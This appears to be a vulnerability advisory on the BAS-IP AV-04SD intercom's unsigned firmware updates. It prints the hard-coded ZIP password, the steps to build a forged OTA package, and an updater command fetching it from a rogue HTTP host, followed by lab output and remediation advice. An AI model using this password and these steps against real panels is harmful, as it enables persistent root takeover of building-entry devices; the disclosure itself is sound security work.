# BAS-IP AV-04SD — Firmware updates are never signature-checked: OTA metadata and image come over plain HTTP, the package is protected only by a hard-coded ZIP password and CRC-32

| Field | Value |
|---|---|
| CVE ID | Pending (reserved) |
| CWE | CWE-494 Download of Code Without Integrity or Authenticity Check (with CWE-347, CWE-798, CWE-319) |
| CVSS 3.1 | 7.1 `CVSS:3.1/AV:A/AC:H/PR:N/UI:R/S:U/C:H/I:H/A:H` |
| Affected firmware | av-04sd-3.14.2-2026-10-26.img (3.14.2, 2026-10-26) |
| SHA-256 | e5861be31524656b3a4c9183466fe9301b22a9624de9091fc08bf0c0fbc2cb09 |
| Vendor | BAS-IP (DNAKE intercom platform, Allwinner SoC, Android 4.4 userland) |
| Firmware ID | B16-24 |
| Report date | 2026-12-29 |

## Summary
The BAS-IP AV-04SD entrance panel installs firmware with the vendor updater `/dnake/bin/bas_upd`. An update
package is a ZIP whose members are "encrypted" with the traditional PKWARE cipher (ZipCrypto) using the fixed
password `Sheej2hu` compiled into the updater; nothing in the update chain verifies a digital signature. The
OTA metadata (`version.json`) and the package itself are fetched with `curl` from an `http://` URL, so an
on-path attacker on the panel's LAN (ARP/DNS spoofing, rogue DHCP, compromised gateway) who intercepts an
update check can serve a crafted package that the unmodified updater accepts (`check: 'version.json'` / `OK`).
Once the package is installed, the attacker's image is written raw to the NAND partition
`/dev/block/nande` and runs as the panel's system software after the reboot — full control of the device.

## Vulnerability Details

**Image format.** The `.img` file is one CramFS v2 file system (24,891,392 bytes) plus a 204-byte trailer
(magic `0x00010000`, size, `0x5B2E5F18`, string `dnake`, rest zeros). There is no container, signature or
public key anywhere in the image; the only integrity value is the CramFS superblock CRC-32 (`0xc4b950e7`).

**Updater configuration (`bin/bas_upd`, ARM EABI5, Bionic, stripped, sha256 `da26d5e1…`).** Its
`.init_array` initializer at `0x2820-0x2840` hands six constants to the updater object (`bl 0x5874`): the
default OTA URL, the download command, the work directory, the target partition and the ZIP password.
`readelf -d` lists only `liblog.so`, `libc.so`, `libm.so`, `libstdc++.so`, `libdl.so` — no crypto library —
and the binary contains no RSA/ECC/SHA-verify symbol or string; the only "crypto" is ZipCrypto inside the
statically linked minizip.

![image](image/1.png)

**What `check` does (`0x89de-0x8ac2`, loop inside function `0x88f0`).** For the package found in
`/dnake/data/update/` the updater opens an archive member with the stored password (`bl 0x4b64`), prints
`check: '<member>'`, streams the member through minizip (`bl 0x4b7a`, CRC-32) and prints `OK`; failures map to
`bad archive` (-100), `param error` (-102), `crc error` (-105) or `arc error %i`. A CRC-32 is recomputable by
anyone, so it is an integrity check against corruption, not an authenticity check. Dynamically (see below)
only the `version.json` member is read: a package whose image member has a flipped byte still passes.

![image](image/2.png)

**OTA transport and package format.** `/dnake/bin/version.json` of the shipped firmware points to
`http://cdn.bas-ip.com/firmware/ota/individual-panels/av-04sd/av-04sd-3.14.2-ota.img` (no TLS). That vendor
package is a ZIP with two ZipCrypto members, `version.json` and `av-04sd-3.14.2-2026-10-26.img`, and opens
with the password embedded in `bas_upd`; its image member is byte-identical to the audited firmware file.
An attacker reproduces this layout with arbitrary content (`poc/craft_ota.py`).

![image](image/3.png)

**From acceptance to flash.** The `upd-file` handler (`0x94f4`) prints the installed and the package version,
parses the package's `version.json` (`0x7248`: `version`, `device_name`, `device_type`, `device_model`, `date`,
`description`, `url_address` must exist), compares the versions (`0x7a6c`, by its observed behaviour) and then calls the burn routine
`0x7d0c` (`0x967a`). The burn routine stops the panel applications (`kill_app : %i`), opens the `.img` member
with the stored password (`unzOpenCurrentFilePassword error`, string `0x829c`) and streams it to the partition
configured at `0x28bc` (`burning...` `0x82c8`, `write: %zd/%zd` `0x82e8`, `unzReadCurrentFile error` `0x82f8`).
The web backend `desktop` drives the same binary for an uploaded file with the argument `update-nck`
(`execl`-style call at `0xcf11c`, `r2 = 0xcf130 "update-nck"`), documented by the updater itself as
"update from file without check file and reboot". The local `upgrade` daemon additionally flashes
bootloader/kernel partitions after a CRC-32 test only (`image crc32 error.`, `burnin_flash start...`) and runs
`sh /var/install.sh` from a ZIP (`burnin_zip`), which turns a forged package into arbitrary root script execution.

## Proof of Concept
Attacker steps (what `poc/craft_ota.py` builds): encrypt `version.json` (version `9.99.99`, model `av-04sd`) and
an arbitrary `av-04sd-9.99.99.img` with ZipCrypto password `Sheej2hu`, store both CRC-32 values in the ZIP
headers, and serve them over HTTP as `version.json` / `poc-ota.img` at the URL the panel is pointed to.

Lab reproduction (unmodified vendor userland in QEMU, see next section):
```sh
bash poc/emu/reproduce.sh        # unpack -> craft -> boot -> PoC steps, ~2 min, writes only <report_dir>/_work
# single steps: poc/unpack_cramfs.py, poc/emu/fetch_deps.sh, poc/craft_ota.py, poc/emu/build_guest.sh,
#               poc/emu/run_vm.py (VM + lab shell), poc/emu/lab.sh, poc/emu/guest_poc.sh (in-guest steps V A B P S D)
```
Observed in the guest (`cd /dnake/data && bas_upd update http://<rogue>/version.json`, rogue server on guest
loopback standing in for the intercepted `cdn.bas-ip.com`):
```
current ver 3.14.2 at 26.10.2026 model: AV-04SD - Panel
url: http://cdn.bas-ip.com/firmware/ota/individual-panels/av-04sd/av-04sd-3.14.2-ota.img
ver 9.99.99 at 29.12.2026 model: AV-04SD - Panel
url: http://127.0.0.1:8080/poc-ota.img
/dnake/bin/curl --connect-timeout 3 --output /dnake/data/update/poc-ota.img http://127.0.0.1:8080/poc-ota.img
check: 'version.json'
OK
```
The attacker package is downloaded over plain HTTP by the vendor `curl` and accepted; a package built with a
different password or with a corrupted `version.json` is refused (exit code 1, no message).

![image](image/5_emulation.png)

## Emulation Verification
- **Level: full-system QEMU** (`user_mode` not needed). `qemu-system-arm -M virt,highmem=off -cpu cortex-a15
  -m 768M` with the Debian `vmlinuz-6.1.0-50-armmp` kernel; the firmware's `/dnake` partition is copied unmodified
  into the initramfs (`bas_upd` sha256 unchanged) and the vendor `/dnake/bin/init.rc` is run with Android `mksh`.
  The Android 4.4 runtime (`/system/bin/linker`, Bionic libraries) comes from Google's API-19 emulator image.
  Command: `python3 -I poc/emu/run_vm.py --work _work --out _work/out` (full argv in
  `poc/emu/evidence/qemu-command.txt`), guest steps via the lab shell: `sh /tmp/guest_poc.sh V|A|B|P|S|D`.
- **Observed (2026-12-29 15:45-15:52 CST, transcripts in `poc/emu/evidence/`):** the vendor stack boots
  (`monitor`, `desktop`, `upgrade`, `dnake_nvs`; TCP 80/81/8554/9800 listening) and `desktop` serves the panel
  UI on :80 with `HTTP/1.1 200 OK`, body identical to the firmware's `http/index.html`.
  * `bas_upd check`, genuine vendor package `av-04sd-3.14.2-ota.img`: `ver 3.14.2 … url: …`, exit 34, no check performed (package version equals the installed 3.14.2).
  * `bas_upd check`, attacker package `poc-ota.img` (declared 9.99.99): `check: 'version.json'` / `OK`, exit 2.
  * same package, one byte of the **image member** changed: still `check: 'version.json'` / `OK` (the payload is not read by `check`).
  * same package, one byte of the **version.json member** changed: exit 1, no output (CRC failure).
  * same package encrypted with another password: exit 1, no output.
  * attacker package named `poc-ota.bin`: still `OK` — the `.img` suffix is not enforced on the package name.
  * `bas_upd update http://127.0.0.1:8080/version.json`: rogue server log shows `GET /version.json` and
    `GET /poc-ota.img`, then `check: 'version.json'` / `OK`, exit 2.

![image](image/4_emulation.png)

| Static finding | Dynamic result |
|---|---|
| No signature verification, no crypto library in `bas_upd` | Confirmed: forged package accepted with `OK` |
| `Sheej2hu` is the package password | Confirmed: genuine vendor package opens with it; other password → exit 1 |
| OTA metadata and image over plain HTTP via `/dnake/bin/curl` | Confirmed: both fetched from the rogue HTTP server |
| Package CRC-32 is the only integrity check | Refined: `check` reads only `version.json`; image member not read at check time |
| Package file name must end in `.img` | Not confirmed: `poc-ota.bin` passes `check` |
| Accepted image is flashed to `/dev/block/nande` | **Not reproduced**: after `OK` the updater exits (code 2) before `kill_app`/`burning...`; partition unchanged |

- **Not verified / limits.** The flash step was not reached in the lab, with `update <url>` and with
  `upd-file <file>`; `bas_upd` reports the reason only to Android logcat (tag `bas_upd`), which the guest cannot
  capture, and NAND/data-partition stand-ins (tmpfs for `/dnake/data`, virtio disk for `nande`) may miss a
  precondition of the real board. About 47 s after the `upd-file` attempt the vendor software rebooted the guest
  (`reboot: Restarting system`, `poc/emu/evidence/console.log`). The earlier boot record in
  `emulation_evidence/` (vendor web UI, HTTP 200, same 1551-byte index) is consistent with this run. The
  MITM position itself was emulated by a server on guest loopback, not by traffic interception.

## Impact
An unauthenticated attacker on the panel's network path who intercepts one update check (manually started or
scheduled by the panel) substitutes the firmware image: persistent code execution with root privileges on the
intercom panel after reboot (calls, audio/video, settings and credentials stored on the panel, its network). Through the `upgrade`
daemon's `burnin_zip`/`burnin_flash` paths a package can also run arbitrary shell commands as root and replace
bootloader/kernel partitions. An authenticated web user gets the same result through the upload endpoint
(`update-nck`, no check at all). CVSS assumes an adjacent on-path attacker (AV:A/AC:H) and that an update check
must be triggered (UI:R; the default of the automatic check was not verified).

## Suggested Remediation
1. Sign the update package (e.g. Ed25519/RSA-PSS over the image) with a vendor key and verify the signature in
   `bas_upd` against a public key stored outside the updatable partition before anything is written; drop the
   reliance on the `Sheej2hu` password and CRC-32.
2. Serve `version.json` and images over HTTPS with certificate validation (or pin the update server), and reject
   downgrades/unknown `device_model` values.
3. Remove the `update-nck` "without check" path from the web upload flow and require the signature check for every
   entry point (upload, OTA, MQTT, `upgrade` daemon).

## Verification notes
Re-verified against the firmware file (read-only; CramFS CRC-32 recomputed and equal to `0xc4b950e7`; sha256 as
in the table): all cited strings at their addresses in `bin/bas_upd` (`0x2860`, `0x288c`, `0x28b0`, `0x28bc`,
`0x28d0`, `0x28d8`, `0x829c`, `0x82c8`, `0x82e8`, `0x82f8`), the disassembly of `0x2820-0x2840`, `0x89de-0x8ac2`
and `0x94f4-0x96a6` (capstone), `readelf -d` of `bas_upd`, the `update-nck` argument in `desktop` (`0xcf0f0`),
the `upgrade` strings and `/bin/version.json`. Deviations from the original analysis report:
1. The usage string of `update-nck` starts at `0x9f78`, not `0x9f7a` (`0x9f7a` is inside the word "update").
2. "`check` requires the `.img` suffix": the suffix test (`0x89de-0x8a1c`) is not a gate on the package name — a
   package named `poc-ota.bin` passes `check` with `OK`.
3. "`check` validates the archive CRC-32": only the `version.json` member is read and CRC-checked; a corrupted
   image member is not noticed by `check`. A corrupted `version.json` or a wrong password makes the updater exit
   with code 1 without printing `crc error`/`bad archive`.
4. New: the password `Sheej2hu` is confirmed as the ZIP password (original report: flow not tracked statically);
   the vendor OTA package layout (ZIP of two ZipCrypto/deflate members) and the plain-HTTP metadata were confirmed
   by analysing the package referenced in `version.json`; with that genuine package (version equal to the installed
   one) `check` exits with code 34 without checking.
5. Not re-verified: role requirements of `/api/system/firmware/update/file`, network reachability of the
   `upgrade` daemon sockets, and the meaning of the 204-byte image trailer.

## References
- Firmware URL: https://cdn.bas-ip.com/firmware/manual/individual-panels/av-04sd/av-04sd-3.14.2-2026-10-26.img
- OTA package (referenced by the firmware's `version.json`): http://cdn.bas-ip.com/firmware/ota/individual-panels/av-04sd/av-04sd-3.14.2-ota.img
- Firmware ID: B16-24 — files: `README.md`, `meta.json`, `image/1-3.png` (static), `image/4_emulation.png`,
  `image/5_emulation.png`, `poc/` (unpacker, package crafter, disassembler, QEMU lab), `poc/emu/evidence/`,
  `emulation_evidence/` (earlier boot record).
